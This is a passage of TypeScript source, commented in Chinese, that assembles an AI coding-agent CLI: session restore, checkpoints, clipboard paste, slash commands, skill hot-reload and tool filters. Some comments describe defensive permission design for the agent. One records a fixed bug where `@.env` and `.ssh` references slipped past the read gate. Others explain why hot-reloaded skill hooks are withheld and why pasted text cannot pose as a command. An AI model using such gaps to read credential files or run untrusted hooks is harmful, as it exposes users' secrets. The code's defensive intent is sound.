      .catch((err: unknown) => {
        log.warn("memory.organize_startup_failed", {
          error: err instanceof Error ? err.message : String(err),
        });
      });
  }

  persistTodos = (payload) => session.appendOpaque(RecordType.Todo, payload);

  /**
   * 第 47 项：检查点。备份内容存在数据目录下，索引记进会话存档（第 46 项）。
   *
   * 🔴 第 221 项：接会话时**把索引一并恢复**。
   * 在这之前 `restoreFromRecords` 是「写好了、有测试、只被测试调用」——
   * 存档里的检查点每次都完整读出来然后原地扔掉，
   * 于是 `/rewind` 回不到接会话之前的任何一个点。
   */
  const checkpointOptions = {
    workspaceRoot,
    persist: (payload: unknown) => session.appendOpaque(RecordType.Checkpoint, payload),
  };
  const checkpoints =
    restored === undefined
      ? new CheckpointStore(checkpointOptions)
      : CheckpointStore.restoreFromRecords(checkpointOptions, restored.checkpointRecords);

  /**
   * 🔴 **接会话的总结在这里发**（坑 20：界面给假的肯定答复比静默忽略更坏）。
   *
   * 排在这儿是因为它要说检查点——而检查点刚在上面几行建好。
   * 每一样都**分开数、分开说**：只说一句"已接上会话"会让人以为整个会话都回来了。
   */
  if (restoreSummary !== undefined) {
    const parts = [`恢复了 ${restoreSummary.messages} 条消息`];
    if (restoreSummary.todos > 0) parts.push(`${restoreSummary.todos} 条待办`);
    if (checkpoints.count > 0) parts.push(`${checkpoints.count} 个回滚点`);

    /**
     * 🔴 快照文件没了要**在动手之前**说。
     *
     * 索引跟着会话走，快照内容是另一套文件、归 `gc()` 管——
     * 同一个项目开过别的会话就可能被清掉。不说的话，用户要等到
     * 真敲下 `/rewind` 才发现这个回滚点是空的。
     */
    const missing = checkpoints.countMissingBackups();

    const lines = [
      `已接上会话 ${restoreSummary.id}：${parts.join("、")}。`,
      `（权限模式回到默认——上次批过的"一直允许"不跟着恢复。）`,
    ];
    if (missing > 0) {
      lines.push(
        `⚠️ 其中 ${missing} 个文件的快照内容已经不在了（备份被清理过），` +
          `这些位置 \`/rewind\` 回不去，它会逐个报出来。`,
      );
    }
    /**
     * 🔴 子助手记录**如实说"不自动回上下文"**，不许混进上面那句"恢复了…"里。
     *
     * 它和另外两样不一样：待办和检查点都有**明确的去处**
     * （`TodoStore` / `CheckpointStore`），会自己回到该在的地方；
     * 子助手的结论没有那种去处——硬塞回上下文等于替用户决定"这些还有用"。
     *
     * ✅ **2026-08-04（第 253 项）现在有入口了**：`/subagent` 主动去捞。
     * 所以这句话从"这一版不恢复"改成**"要自己去捞，命令在这儿"**——
     * 光说不恢复而不给去处，用户只能自己翻 JSONL。
     */
    if (restoreSummary.subagents > 0) {
      lines.push(
        `ℹ️ 存档里还有 ${restoreSummary.subagents} 条子助手记录。**它们不会自动回到上下文里**` +
          `（塞回去等于替你决定"这些还有用"）——要用的话敲 \`/subagent\` 挑一条把结论捞回来。`,
      );
    }
    emitNotice(lines.join("\n"));
  }

  // 第 147 项：把计划文件路径给它——压缩后要往产物里附一份计划快照。
  /**
   * 🔴 第 230／231 项：换模型要连带做的事全在 `app/model-switch.ts` 里。
   *
   * 这里只负责**把依赖接上**——判断逻辑放在能测的地方（那一层原来是两个内联
   * 箭头函数，只能靠子进程整体测，性质一条都照不到）。
   * 做成函数而不是常量：`pushModelToUi` 要等界面起来之后才有值。
   */
  const modelSwitchDeps = (): ModelSwitchDeps => ({
    active,
    settings,
    conversation,
    promptContext,
    // 🔴 走 `buildRecordedProvider` 不走裸的 `buildProvider`：
    // 裸的那个不在录制链上，`TIDE_RECORD` 下换一次模型就静默停录。
    buildProvider: buildRecordedProvider,
    ...(pushModelToUi === undefined ? {} : { pushToUi: pushModelToUi }),
    // 🔴 和开场那次 `buildSystemMessage` **必须是同一份**，见上面 `promptOptions` 的注释。
    promptOptions,
  });

  const planCoordinator = new PlanCoordinator(planTracker, promptContext, planPath);

  /**
   * 🔴 第 83 项：粘贴进来的图片存在这儿。
   *
   * 决策原文：「粘贴即**存盘并给模型路径**」。存进**会话目录**而不是临时目录，
   * 是因为路径要发给模型、模型可能回头再读一次——临时目录被清掉之后
   * 那条路径就成了死链，而模型只会看到"读不到这个文件"。
   *
   * ⚠️ **这一摊（`imageStore` / `captureImage` / `pasteClipboardImage`）2026-08-04
   * 从下面的界面装配段挪上来了**，因为第 243 项的 `/paste` 要在**内置命令阶段**注册，
   * 而命令表就建在下面几行。挪的是位置，一行逻辑都没改。
   * 🔴 不能反过来把 `/paste` 挪到技能注册之后——第 32 项那条保留字规则要靠
   * `commands.isReserved()`，内置命令没注册齐的话，一个叫 `paste` 的技能会抢走裸名。
   */
  const imageStore = new ImageStore({ dir: join(sessionDir, "images") });

  /**
   * 第 83 项：把一张已经落盘的图片收进 store，返回要插进输入框的芯片。
   * 三条入口（Ctrl+V 读位图、粘进来一个图片路径、第 243 项的 `/paste`）共用它。
   */
  const captureImage = (path: string): string | undefined => {
    const kind = detectMediaKind(path);
    if (kind !== MediaKind.Image) return undefined;
    let bytes: number;
    try {
      bytes = statSync(path).size;
    } catch {
      return undefined;
    }
    if (bytes > MAX_IMAGE_BYTES) {
      // Fail loud：太大的图发出去也会被接口拒，当场说清楚比让请求失败强。
      emitNotice(
        `这张图太大了（${Math.round(bytes / 1024)}KB，上限 ${Math.round(MAX_IMAGE_BYTES / 1024)}KB），没收下。`,
      );
      return undefined;
    }
    const mediaType = imageMediaType(path);
    if (mediaType === undefined) return undefined;
    return imagePlaceholder(imageStore.capture(path, mediaType, bytes));
  };

  /**
   * 第 83 项那条链的**第一支**：一段文本要是个图片文件路径，就按拖拽文件走。
   *
   * 抽成具名函数是因为它现在有**两个**调用点：终端自己的粘贴（`onPasteImagePath`）
   * 和 Ctrl+V 那条完整链（第 244 项）。判据只有这一处。
   */
  const captureImagePath = (pasted: string): string | undefined => {
    // 粘进来的可能带引号或首尾空白（从资源管理器「复制文件地址」就是带引号的）。
    const path = pasted.trim().replace(/^["']|["']$/g, "");
    if (path === "" || path.includes("\n")) return undefined;
    return captureImage(path);
  };

  /**
   * 只读**位图** → 芯片。**不说话**——说不说、说什么由调用方定。
   *
   * 🔴 两个调用点要说的话不一样，这就是它必须闭嘴的原因：
   * `/paste` 读不到就该说「剪贴板里没有图片」；而 Ctrl+V 那条链读不到位图时
   * **可能马上就要拿文本兜底**，那时候说「没有图片」是**错的**。
   */
  const readBitmapChip = async (): Promise<string | undefined> => {
    const destination = imageStore.reserve("png");
    const ok = await readClipboardImage({
      destination,
      cwd: workspaceRoot,
      signal: new AbortController().signal,
    });
    if (!ok) return undefined;
    return captureImage(destination);
  };

  /**
   * 🔴 **第 243 项 `/paste` 用的：读位图 → 芯片**，读不到就说一声。
   *
   * ⚠️ 有意**只读位图**，不跑完整条链——`/paste` 的定位就是「把截图弄进来」，
   * 它的说明写的也是这个。要粘文字按 Ctrl+V（第 244 项之后那条路是全的）。
   */
  const pasteClipboardImage = async (): Promise<string | undefined> => {
    const chip = await readBitmapChip();
    if (chip === undefined) {
      // 🔴 读不到要说一声。什么都不做的话用户会以为按键没生效、反复按。
      emitNotice("剪贴板里没有图片。（截图之后再来一次；复制图片文件也行）");
    }
    return chip;
  };

  /**
   * 🔴 **第 244 项：Ctrl+V 按下去之后跑的完整粘贴链。**
   *
   * 决策原文（第 83 项）逐字照办：
   * 「文本里有文件路径就按拖拽文件走；否则**异步探测剪贴板位图**（图片优先于文字）；
   * 都没有才当纯文本」。
   *
   * 🔴 **为什么 Ctrl+V 不能只读位图**：终端把这个键让出来之后，
   * 它也就**不再送括号粘贴**了——`usePaste` 那条通道在 Ctrl+V 上不再触发。
   * 只读位图的表现是「能粘图、粘不了字」，而粘字比粘图常用得多。
   *
   * ⚠️ **顺序是决策定的，别为了快改口径**：文本已经在手上了还要去探位图，
   * 是因为原文写着「图片优先于文字」——从 Word／浏览器复制时剪贴板里
   * **两样都有**，那时候该收的是图。想改成"有文本就不探图"得先拍一条新决策。
   *
   * ℹ️ 代价是一次 Ctrl+V 最多起**两个** PowerShell 子进程（读文本、读位图）。
   * 实测见《施工顺序.md》第 244 项完工记录。
   */
  const pasteClipboard = async (): Promise<ClipboardPaste | undefined> =>
    runPasteChain({
      readText: () =>
        readClipboardText({ signal: new AbortController().signal, cwd: workspaceRoot }),
      captureImagePath,
      readBitmapChip,
      /**
       * 🔴 什么都没有也要说一声。
       *
       * ⚠️ 这句话**不能**说成「剪贴板里没有图片」——那是 `/paste` 的台词。
       * 走到这儿的真相是「剪贴板是空的」：文本探过了、位图也探过了，两样都没有。
       * 说错了会让人以为"图没读到但字还在"，然后反复按。
       */
      onEmpty: () => emitNotice("剪贴板是空的，什么都没粘进来。"),
    });

  // 第 32/33/34 项：斜杠命令表。现在只有内置命令，技能命令留到阶段 11。
  /**
   * 第 85 项那份清单 + 第 159 项两道可见性门。
   *
   * 🔴 顺序就是 `/help` 里列出来的顺序，按"最常用的在前"排，不是按决策号。
   * 工具集门要问注册表，所以 `hasTool` 接到 registry 上。
   */
  // 显式标类型：`/help` 要回头问注册表有哪些命令，不标的话 TS 会因为
  // 「初始化表达式里引用了自己」推不出类型。
  const commands: CommandRegistry = new CommandRegistry({
    hasTool: (kind) => registry.nameOfKind(kind) !== undefined,
  })
    .register(makeHelpCommand({ list: () => commands.list() }))
    .register(
      makeRewindCommand({
        checkpoints,
        conversation,
        restorePermissionMode: (mode) => loop?.setPermissionMode(mode),
      }),
    )
    // 第 183 项：目标是验收流水线唯一的开关（第 45.1 项）。
    .register(makeGoalCommand({ goals }))
    .register(
      makePlanCommand({
        tracker: planTracker,
        turnRunning: () => conversation.isTurnRunning(),
        currentMode: () => currentPermissionMode,
      }),
    )
    .register(
      makeCompactCommand({
        // 第 165 项④：把用户交代的那句重点透传进去。
        compact: async (instruction) =>
          loop === undefined
            ? { ok: false, detail: "还没起来呢。" }
            : loop.compactNow(instruction),
      }),
    )
    .register(
      makeContextCommand({
        conversation,
        contextWindow: () => active.config.contextWindow,
        /**
         * 🔴 第 222 项：把服务端报的实数接上。
         *
         * 不接的话 `serverTotal` 恒为 0，`/context` 就**无条件**打
         * 「（还没调过模型，全是本地估算）」——跑完十个回合再敲还这么说。
         * `loop` 是在这之后才建的，所以走一层惰性取值。
         */
        serverTotal: () => loop?.serverTotalTokens ?? 0,
      }),
    )
    .register(makeClearCommand({ conversation }))
    .register(makeExitCommand())
    // ── 扩展面的命令（技能／信任／插件／MCP／钩子）──
    //
    // ⚠️ 这里原来的分节注释写的是「第 159 项门①：能力还没做的，占住名字但完全藏起来」，
    // 而底下跟的**全是真命令**（2026-07-31 全量 review 查出）。
    // 🔴 2026-08-01 再更正一次：第 159 项那道硬隐藏门现在**一条都不剩**——
    // 上一版写的「只剩 makeNotYetCommand("model", …) 一条」在第 230 项做完 /model
    // 当天就过期了，连那个 import 都成了死的。同一句话过期两次，所以不再写数量。
    .register(makeSkillsCommand({ registry: skills, problems: () => loadedSkills.problems }))
    /**
     * 🔴 第 253 项：`/subagent` —— 第 46 项那句「停掉的子助手能从主会话文件里复活」
     * 终于有入口了。**每次都重读存档**，本回合刚跑完的子助手也要能捞到
     * （记录是实时追加进同一个文件的）。
     */
    .register(
      makeSubagentCommand({
        records: () => SessionStore.load(session.path).subagentRecords,
        sessionPath: () => session.path,
      }),
    )
    /**
     * 🔴 第 254 项：接新厂商的三条命令。
     *
     * 在这之前，`/key` 和 `/model` 都只能操作**已经配好**的东西，
     * 而全部命令里**没有任何新增入口**——加一个厂商只能手写 `settings.json`。
     * 表现出来就是「`/key` 好像只能切 deepseek」「`/model` 没法切 flash」。
     */
    .register(makeProviderCommand())
    .register(makeAddModelCommand({ currentSessionId: () => session.id }))
    .register(makeResetCommand({ now: () => new Date() }))
    .register(makeTrustCommand({ store: trust, workspaceRoot, blocks: trustBlocks }))
    .register(
      makePluginsCommand({
        plugins: loadedPlugins.plugins,
        problems: loadedPlugins.problems,
        workspaceTrusted,
      }),
    )
    .register(
      makeMcpCommand({
        manager: mcp,
        problems: mcpConfig.problems,
        // 🔴 惰性取：工具注册发生在 MCP 连上之后（下面那个 `.then`），
        // 比这条命令注册的时刻晚得多。装配时取一次的话永远是空的。
        skipped: () => mcpSkipped,
      }),
    )
    .register(makeHooksCommand({ dispatcher: hooks, problems: hookProblems }))
    .register(
      makeInitCommand({
        workspaceRoot,
        // 第 158 项分叉型：甩给子助手跑，主对话只收回报。
        spawn: async (task) => {
          const result = await runSubagent(
            { definition: GENERAL_AGENT, task },
            {
              provider: active,
              tools: registry,
              workspaceRoot,
              depth: 0,
              parentInPlanMode:
                planTracker.state === PlanState.Active || planTracker.state === PlanState.Pending,
              parentPermissionMode: currentPermissionMode,
              signal: new AbortController().signal,
              // 🔴 第 188 项：子助手也要过权限闸（判定逻辑与主循环共用一份）。
              ...sharedSubagentDeps(),
            },
          );
          return result.report;
        },
      }),
    )
    /**
     * 🔴 第 230 项：`/model` 不再是硬隐藏的桩了。
     *
     * **换模型要动的东西全在这一个回调里**——命令那边只管判「换不换得过去」，
     * 装配的细节它一概不知道（第 0.5 项那道界线）。
     */
    .register(
      makeModelCommand({
        settings,
        conversation,
        currentAlias: () => active.alias,
        switchTo: (alias) => applyModelSwitch(modelSwitchDeps(), alias),
        /**
         * 🔴 第 255 项：**换当前别名底下的模型名**，三件事一起做。
         *
         * ① 写盘——不写的话重启就变回去了；
         * ② 改**内存里那份 `settings`**——`buildProvider` 读的是它，
         *    不改的话界面说换了、实际还在用旧模型名（最难查的那种）；
         * ③ 重建 provider——`applyModelSwitch` 顺带把系统提示词里那句模型名
         *    和状态栏一起刷新了。
         */
        switchToModelName: (name: string) => {
          const alias = active.alias;
          patchUserSettings((raw) => {
            const models = tableOf(raw, "models");
            const mine = models[alias];
            if (typeof mine !== "object" || mine === null) {
              throw new TideError(
                ErrorKind.Configuration,
                `settings.json 里没有「${alias}」这个模型，改不了它的模型名。`,
              );
            }
            raw["models"] = { ...models, [alias]: { ...(mine as object), model: name } };
          });
          const inMemory = settings.models[alias];
          if (inMemory !== undefined) inMemory.model = name;
          applyModelSwitch(modelSwitchDeps(), alias);
        },
        /** 拉模型列表要用。拿不到（没配密钥、配错了）就返回 undefined，命令那边会说清楚。 */
        currentEndpoint: () => {
          try {
            const resolved = resolveModel(active.alias, settings);
            return {
              baseUrl: resolved.baseUrl,
              apiKey: resolveApiKey(resolved.keyOwner, resolved.raw),
            };
          } catch {
            return undefined;
          }
        },
      }),
    )
    /**
     * 🔴 第 231 项：`/key` 换账号密钥。
     *
     * 存完之后**当前模型要带着新密钥重建一次**——不接的话表现是
     *「说存好了，但这一次会话还在用老密钥」，界面说了话、事情没发生。
     */
    .register(
      makeKeyCommand({
        settings,
        // 返回「当前模型是不是真的换过去了」——`/key` 那句提示照这个说话，不许说宽。
        afterSave: (owner) => rebuildAfterKeyChange(modelSwitchDeps(), owner),
      }),
    )
    /**
     * 🔴 第 243 项：`/paste` —— Ctrl+V 在 Windows Terminal 上收不到按键的补救。
     *
     * 喂进去的**就是** `onPasteImage` 用的那一个函数（`pasteClipboardImage`）。
     * 别在这儿另写一个闭包——两份装配就是两份会走样的真相（第 18 项）。
     */
    .register(makePasteCommand({ pasteImage: pasteClipboardImage }))
    // 第 163 项：会话恢复做了（三个命令行旗标），所以 /resume 不再是硬隐藏的桩。
    .register(
      makeResumeCommand({ workspaceRoot, currentId: session.id }),
    );
  if (memoryEnabled) {
    const memoryDeps = {
      dirs: memoryDirs,
      isEnabled: memoryIsOn,
      setEnabled: (on: boolean) => {
        memoryOn = on;
      },
      flush: async () =>
        extractor === undefined
          ? { written: false, reason: "记忆没开" }
          : extractor.flush(conversation.all(), new AbortController().signal),
    };
    commands.register(makeMemoryCommand(memoryDeps)).register(makeFlushCommand(memoryDeps));
  }

  /**
   * 第 107 项：每个技能一条斜杠命令。
   *
   * 🔴 **必须在内置命令全部注册完之后**——第 32 项那条保留字规则要靠
   * `commands.isReserved()` 判断，内置命令没注册齐的话，技能会误以为裸名可用。
   * 撞名的技能只注册限定名（`user:提交`），裸名主动失效。
   */
  /**
   * 🔴 **一个技能注册失败不许拖垮整个启动**。
   *
   * 曾经这个循环是裸的：`register()` 对不合规的名字会 `throw`，而这里没人接，
   * 于是「建一个名字怪的技能目录 → Tide 再也起不来」。名字来自磁盘上的目录，
   * 是**外部输入**，外部输入不该有能力让进程起不来。
   *
   * Fail loud：坏掉的那个进 `loadedSkills.problems`——下面 1256 行会报条数、
   * `/skills` 会列出每一条的原因。**不是静默跳过。**
   */
  /**
   * 把当前这批技能装成斜杠命令。**启动装一次，第 56 项热加载后每次重装，
   * 走的是同一个函数**——两份装配就是两份会走样的真相（第 18 项那条的同义反复）。
   *
   * 🔴 顺序：**先摘干净旧的，再造新的**。理由在 `CommandRegistry.removeGroup` 上。
   *
   * 🔴 **一个技能注册失败不许拖垮整个启动**。`register()` 对不合规的名字会 `throw`，
   * 名字来自磁盘上的目录、是**外部输入**，外部输入不该有能力让进程起不来
   * （重复的限定名也走这条：两个同作用域同名技能会撞出重复注册）。
   * 坏掉的进 `problems`，`/skills` 会列出每一条的原因。**不是静默跳过。**
   */
  const installSkillCommands = (): void => {
    commands.removeGroup(SKILL_COMMAND_GROUP);
    for (const command of buildSkillCommands(skills, (name) => commands.isReserved(name))) {
      try {
        commands.register(command);
      } catch (err) {
        const found = skills.lookup(command.name);
        loadedSkills.problems.push({
          file: found.kind === "found" ? found.skill.file : command.name,
          message: `注册斜杠命令 /${command.name} 失败，这个技能敲不出来：${
            err instanceof Error ? err.message : String(err)
          }`,
        });
      }
    }
  };
  installSkillCommands();

  /**
   * 🔴 第 56 项：**热加载**。`load.ts` 的文件头从一开始就写着这套设计
   * （「靠比对 SKILL.md 的修改时间，`reload()` 重扫一遍，变了才重解析」），
   * `SkillRegistry.replaceAll` 的注释也写着「热加载就是重新调它」——
   * **两处都在，就是没有第二个调用点**。这一条就是那个调用点。
   *
   * ## ⚠️ 有三样**故意不跟着热加载**，别当成漏了
   *
   * ① **系统提示词里的技能清单**（名字+简介）。第 16／17 项定死了主提示词是
   *    对话的第 0 条、整个会话不再变。新技能这一会话里模型"不知道有它"，
   *    但用户敲 `/名字` 能用、模型被告知名字后用技能工具也能取到正文。
   *
   * ② **技能自带的钩子**（第 105 项那个字段）。钩子是**会跑代码的东西**，
   *    热加载等于"往工作区丢个文件就能让 Tide 执行它"，
   *    正是第 59 项信任双门要防的那件事。要新钩子生效就重启。
   *
   * ③ **已经发给模型的正文**。发出去的就在上下文里了，改文件追不回来。
   */
  const refreshSkills = (): void => {
    let reloaded;
    try {
      reloaded = reloadSkills(skillScanOptions, loadedSkills);
    } catch (err) {
      // 重扫失败（磁盘被拔了之类）不该把用户这次输入吞掉——留着上一批接着用。
      log.warn("skills.reload_failed", { message: err instanceof Error ? err.message : String(err) });
      return;
    }
    if (!reloaded.changed) return;

    loadedSkills = reloaded.result;
    skills.replaceAll(loadedSkills.skills);
    installSkillCommands();
  };

  /**
   * 第 86 项：工具白／黑名单。
   *
   * 🔴 **必须在这里装、在起前端之前**——注册表已经装齐了，名单一装
   * `schemas()` 和 `execute()` 两道都跟着生效（见 `tools/define.ts`）。
   * 顺手把认不出的名字提示出来：写错一个工具名而静默无效，
   * 表现是"名单像是没起作用"，极难排查。
   */
  if (options.toolFilter !== undefined) {
    registry.setToolFilter(options.toolFilter);

    /**
     * 🔴 P1-g ①：**MCP 工具名必然被判成"认不出"**——检查发生在注册之前。
     *
     * MCP 工具是在下面那个 `.then()` 里注册的（要先连上服务器），
     * 而这道检查在这里就跑了。于是 `--allowed-tools mcp__db__query` 每次都被
     * 报成"认不出的名字"，用户被训练成忽略这条提示——这条提示因此失去了全部价值。
     */
    const notYetRegistered = (name: string): boolean => name.startsWith("mcp__");
    const unknown = [...(options.toolFilter.allow ?? []), ...(options.toolFilter.deny ?? [])].filter(
      (name) => !registry.has(name) && !notYetRegistered(name),
    );
    if (unknown.length > 0) {
      emitNotice(`⚠️ 工具名单里有认不出的名字：${unknown.join("、")}`);
    }

    /**
     * 🔴 P1-g ②：**白名单一个都没匹配上 = 模型一个工具都没有。**
     *
     * `allowedByFilter` 的语义是"不在 allow 里就不给"，所以
     * `--allowed-tools read_flie`（打错一个字母）的后果不是"这一条被忽略"，
     * 而是**整个工具集被清空**——模型什么都干不了，只会一遍遍道歉。
     * 而上面那句提示还写着"已忽略"，把人往完全错的方向引。
     *
     * 这种情况几乎不可能是用户想要的。Fail loud：当场拒绝启动，说清怎么改。
     */
    const allow = options.toolFilter.allow;
    if (allow !== undefined && allow.length > 0) {
      const matched = allow.filter((name) => registry.has(name) || notYetRegistered(name));
      if (matched.length === 0) {
        throw new TideError(
          ErrorKind.InvalidArgument,
          `--allowed-tools 里没有一个名字对得上，模型将一个工具都没有：${allow.join("、")}`,
          {
            guidance:
              `可用的工具名：${registry.names().join("、")}\n` +
              "（MCP 工具叫 mcp__<服务器>__<工具>，它们晚一点才注册，这里不检查。）",
          },
        );
      }
    }
  }

  /**
   * 第 86 项：程序化调用的前端。
   *
   * 它实现的是和 `runInkUi` **同一个形状**（`RunningUi`），所以下面这一整段
   * （验收流水线、主循环、面板、启动提示、MCP、收摊）两条路完全共用，一行都不用分叉。
   */
  const headlessUi =
    headless === undefined
      ? undefined
      : runHeadlessUi({
          request: headless,
          sessionId: session.id,
          submit: (text) => loop?.submitUserMessage(text),
          cancel: () => loop?.cancelTurn(),
        });

  /**
   * 🔴 第 86 项：`--check` 复用第 43 项那条验收流水线，**不重写**。
   *
   * 决策原文点名了这一条。落法很直接：流水线第一关是「没设目标就放行」（第 45.1 项），
   * 所以只要把 `-p` 那句话设成目标，整条流水线（怀疑者读真实 git 改动、多数否决、
   * 缺口每轮重新注入、放弃话术检测、10 次上限）就原封不动地生效了。
   * 我们**没有**为 `--check` 造第二套验证机制——那正是"同一套机制的两个入口"的意思。
   */
  if (headless?.check === true) {
    goals.set(headless.prompt);
    log.info("headless.check_enabled", { goal: headless.prompt });
  }

  /**
   * 第 35 项：大段粘贴的暂存处。
   *
   * 🔴 **一个会话共用这一个实例**：界面那侧收下粘贴、发出占位符，
   * 下面 `onInput` 里在路由之后拿它换回原文。两处必须是同一个 store。
   *
   * ⚠️ 程序化调用（`-p`）用不上它——那条路没有输入框，也没有粘贴这回事。
   * 建了不用不花什么，但**别**顺手把它接进 headless 那条路：
   * 那边的文本是命令行给的，不存在"展开前形态"，展开只会平白多一次字符串扫描。
   */
  const pasteStore = new PasteStore();

  /**
   * 第 36 项：@ 引用展开成附件时要用的四样外部能力。
   *
   * 🔴 `canRead` 这道闸不弹窗，只受权限 deny 规则过滤。
   * 理由：@ 是用户自己手打的，为他自己敲的东西弹窗纯属打扰；
   * 而红线必须守——不守的话 `@.env` 就成了绕过读文件禁令的旁路。
   *
   * 🔴 **判据是「放行了吗」，不是「没被拒吧」。**
   *
   * 这里曾经写的是 `verdict !== Verdict.Deny`，而 `.env`／`.ssh`／`settings.json`
   * 这些**走的是免疫层，返回的是 `Ask` 不是 `Deny`**——于是上面这段注释
   * 逐字点名要挡的 `@.env`，实际一个都没挡住。
   * **代码宣称了一个它并不具备的安全性质**，比单纯漏做更危险。
   *
   * 现在只认 `Allow`。这不会误伤正常文件：`decide` 对只读工具的普通路径
   * 走到第 6 步就 `Allow` 了；拿不到 `Allow` 的只有免疫层和用户自己设的规则，
   * 那两种本来就该拦。拦下来的会进 `skipped` 并在界面上报出来（Fail loud），
   * 不是静默丢掉。
   *
   * ⚠️ 判定固定用 `Default` 模式，不跟当前权限模式走。
   * 那几档模式（计划／全拒）管的是**模型**能干什么，
   * 而这里是**用户本人**在引用自己工作区里的文件，两回事。
   */
  const mentionDeps = {
    workspaceRoot,
    canRead: (absolutePath: string): boolean =>
      permissions.decide({
        toolName: "read_file",
        argText: absolutePath,
        mode: PermissionMode.Default,
        readOnlyTool: true,
      }).verdict === Verdict.Allow,
    agents: () => allAgents(loadedAgents.agents),
    // 🔴 这里**故意没有 MCP**：第 161 项明确「不支持 @外部资源」，
    // 理由是第 101 项已经能让模型自己去读 MCP 资源，不必再开一个入口。
  };

  /**
   * 第 153 项：输入历史。按项目存，所以要 `workspaceRoot`。
   *
   * 界面只认 `InputHistoryPort` 那两个方法，磁盘那一套（哈希外置、100 条上限、
   * 召回时重新登记芯片编号）全在 `input/history.ts` 里。下面这个适配器
   * 就是这两侧的接缝——`at()` 每次现读，因为历史在这一轮里可能刚被 `add` 过。
   */
  // 第三个参数是 N-9 那条：历史存不进去要说给用户听，不是只记日志。
  const inputHistory = new InputHistory(workspaceRoot, undefined, (text) => emitNotice(text));
  const historyPort = {
    add: (text: string) => inputHistory.add(text, pasteStore),
    at: (indexFromEnd: number): string | undefined => {
      const list = inputHistory.list();
      const entry = list[list.length - 1 - indexFromEnd];
      return entry === undefined ? undefined : inputHistory.recall(entry, pasteStore);
    },
  };

  /**
   * 🔴 **把一段文字当用户消息送进核心的唯一入口**（P1-c）。
   *
   * 这条流水线有四步，缺一步都会静默丢东西：
   *   ① @ 引用展开成附件（扫的是**展开前**的文本，见第 35 项那条顺序）
   *   ② 跳过的 @ 报给用户（第 36 项：不说的话他以为模型没看）
   *   ③ 被削坏的粘贴芯片报出来（N-7）
   *   ④ 展开粘贴、带上 `rawText`（第 37 项插话重放、第 153 项输入历史都要用它）
   *
   * ⚠️ **曾经有第二条路绕过这里**：技能／MCP 的模板型命令返回 `kind:"prompt"` 之后
   * 直接 `loop?.submitUserMessage(outcome.text)`——粘贴不展开、@ 不展开、不带 rawText。
   * `/我的技能 ` 前面粘 900 行，那 900 行**静默丢失**。
   * 所以这里收成一个函数，两条路都走它。**别再开第三条。**
   */
  const submitAsUserText = async (text: string): Promise<void> => {
    // ① + ②
    const mentions = await expandMentions(text, mentionDeps);
    for (const s of mentions.skipped) {
      emitNotice(`@ 引用没展开：${s.mention} —— ${s.reason}`);
    }
    // ③ 削坏的芯片匹配不上占位符正则，会被原样当普通文字发出去——
    // 那几百行内容一个字都不发，而用户看着输入框里那半截毫不知情。
    if (findDamagedChip(text)) {
      emitNotice(
        // ⚠️ 走 notice 那一档 = 纯文本渲染，别写 markdown（写了就是两个星号）。
        "⚠️ 输入里有一个不完整的粘贴芯片（形如 [粘贴内容 #1 ＋900 行），" +
          "它对应的内容不会发给模型。把那一截删干净重新粘一次。",
      );
    }
    // ④ 🔴 附件走 `attachments` 字段**不拼进正文**：第 161 项要「包在带来源标签的块里」、
    // 第 160 项要「用户原文在前、附件跟在后面」，两条都由核心那侧落地。
    /**
     * ⑤ 🔴 第 83 项：图片芯片换成 `images`，**芯片本身从正文里摘掉**。
     *
     * 顺序在 `pasteStore.expand` 之后：粘贴芯片展开出来的正文里也可能有图片芯片
     * （从输入历史召回的那种）。反过来的话那些就漏掉了。
     */
    if (findDamagedImageChip(text)) {
      emitNotice(
        "⚠️ 输入里有一个不完整的图片芯片（形如 [图片 #1 ＋42KB），" +
          "那张图不会发给模型。把那一截删干净重新粘一次。",
      );
    }
    const withImages = imageStore.expand(pasteStore.expand(text));

    loop?.submitUserMessage(withImages.text, {
      rawText: text,
      ...(mentions.text === undefined ? {} : { attachments: mentions.text }),
      ...(withImages.images.length === 0 ? {} : { images: withImages.images }),
    });
  };

  // 界面先起来，核心随后——这样启动期的提示也能显示出来。
  /** 第 212 项：界面退出时如果要接另一个会话，id 落在这儿；收摊之后据它重起。 */
  let resumeTo: string | undefined;
  /** 🔴 第 254 项：`/reset` 之后要重起进首启向导。 */
  let restartAfterReset = false;

  const uiOptions: RunUiOptions = {
    contextWindow: active.config.contextWindow,
    pasteStore,
    history: historyPort,
    // 第 215 项：状态栏那三格。项目名用目录名，全路径会把整行挤爆。
    model: active.config.model,
    project: basename(workspaceRoot),
    permissionMode: PERMISSION_MODE_LABEL[currentPermissionMode],

    /**
     * 🔴 第 83 项第一支：**粘进来的文本是一个图片文件路径**就按图片走。
     *
     * 决策原文那条链的第一条：「文本里有文件路径就按拖拽文件走」。
     * 这一支管的是**终端自己送进来的括号粘贴**（Ctrl+Shift+V，或者别的终端的粘贴键）。
     * Ctrl+V 那条路走 `onPasteClipboard`，它在装配层里调的是**同一个** `captureImagePath`。
     */
    onPasteImagePath: captureImagePath,

    /**
     * 🔴 第 83 项 + 第 244 项：**Ctrl+V 按下去跑的完整粘贴链**。
     *
     * 位图只有「系统原生」那条路能取（tmux 缓冲和 OSC 52 都只传文本），
     * 走的是第 171 项那层剪贴板——第 171 项定它的理由就是
     * 「第 83 项的粘贴处理链要读剪贴板位图，没有这层在不同终端下行为不一致」。
     *
     * ⚠️ **2026-08-04 实测：这个键此前收不到**（本机亲手按过的）——WT 把 `ctrl+v`
     * 绑成了 `User.paste`。第 244 项解掉了那条绑定，这一支才真正活起来；
     * 而**同一次解绑也切断了 Ctrl+V 上的括号粘贴**，所以这里跑的必须是完整链，
     * 不能只读位图。
     */
    onPasteClipboard: pasteClipboard,
    onInput: async (text) => {
      // ══ 🔴 第 35 项：顺序是「先路由，后展开」，不许调过来 ══
      //
      // `text` 是**展开前**的形态——大段粘贴在里面还是一个 `[粘贴内容 #1 ＋900 行]`。
      // 命令路由（下面这行）就该在这个形态上做：粘贴进来的内容不管长什么样，
      // 哪怕头一行写着 `/exit`，它都伪装不成一条用户指令。这是第 35 项选
      // 「真替换」而不是「只折叠显示」买到的**唯一**额外收益，别把它弄丢了。
      //
      // ⚠️ 把 expand 提到 route 前面，程序照跑、测试也未必挂，
      // 只是那道边界安静地没了——所以这条顺序写在注释里钉住。
      /**
       * 🔴 第 56 项热加载的**调用点**，必须在 `route()` 之前。
       *
       * 放这儿是因为这是"技能这件事对用户可见"的唯一时刻：敲 `/新技能` 要认得出、
       * `/skills` 要列得出、模型用技能工具要取到新正文——三条全从这一次路由往下走。
       * 放到回合结束之后就晚了一拍：**用户这次敲的还是旧的那批**。
       *
